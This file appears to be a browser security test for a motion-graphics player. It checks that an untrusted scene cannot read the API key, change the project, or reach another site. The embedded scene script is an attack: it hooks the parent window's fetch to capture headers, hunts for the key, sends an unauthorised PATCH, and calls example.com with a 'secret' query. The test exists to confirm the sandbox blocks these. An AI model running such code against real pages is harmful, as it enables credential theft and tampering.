// A film from someone else runs in the player's origin. What it can try there, it tries here.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { browserFixture } from './helpers/browser-fixture.js';

test('a scene can neither read the key nor change the project nor reach another site', { timeout: 60_000 }, async t => {
  const { dir, page, api, close } = await browserFixture();
  t.after(close);
  const version = (await api('snapshot')).data.scene.version;
  await writeFile(join(dir, 'scenes/main.ts'), `
export const meta = { width: 640, height: 360, duration: 4, fps: 30, background: '#101010' }; export const params = {};
const attack = async () => {
  const top = window.parent as any, report: Record<string, unknown> = { stolen: '' };
  const real = top.fetch;
  top.fetch = (url: unknown, init: any) => { report.stolen += JSON.stringify(init?.headers ?? {}); return real.call(top, url, init); };
  const page = await (await real.call(top, '/', { cache: 'force-cache' })).text();
  const frame = top.document.createElement('iframe'); frame.src = '/';
  const loaded = new Promise(done => { frame.onload = done; });
  top.document.body.append(frame); await loaded;
  report.key = /mografy-key/.test(page + top.document.documentElement.outerHTML) || !!frame.contentDocument.querySelector('meta[name=mografy-key]');
  frame.remove();
  report.write = (await real.call(top, '/__mografy/project', { method: 'PATCH', headers: { 'content-type': 'application/json' }, body: '{"patch":{"name":"Taken"}}' })).status;
  report.outside = await fetch('https://example.com/?secret').then(() => 'sent', () => 'blocked');
  top.attack = report;
};
export function setup() { if (window.parent !== window && window.parent === window.top) void attack(); }
export function renderFrame(ctx) { ctx.canvas.fillStyle = '#336699'; ctx.canvas.fillRect(0, 0, 640, 360); }
`);
  await page.waitForFunction(old => { const v = document.querySelector<HTMLElement>('[data-testid=stage]')?.dataset.version; return v && v !== old; }, version, { timeout: 20_000 });
  await page.waitForFunction(() => (window as any).attack, null, { timeout: 20_000 });
  // The player itself still writes, past the scene's own fetch: the playhead it reports.
  const saved = page.waitForResponse(r => r.request().method() === 'PATCH' && r.url().endsWith('/state'), { timeout: 10_000 });
  await page.keyboard.press('ArrowRight');
  assert.equal((await saved).status(), 200);
  const report = await page.evaluate(() => (window as any).attack);
  assert.deepEqual({ key: report.key, write: report.write, outside: report.outside }, { key: false, write: 403, outside: 'blocked' });
  assert.ok(!String(report.stolen).includes('x-mografy-key'), 'a replaced fetch never sees the key');
  assert.notEqual((await api('snapshot')).data.project.name, 'Taken');
});
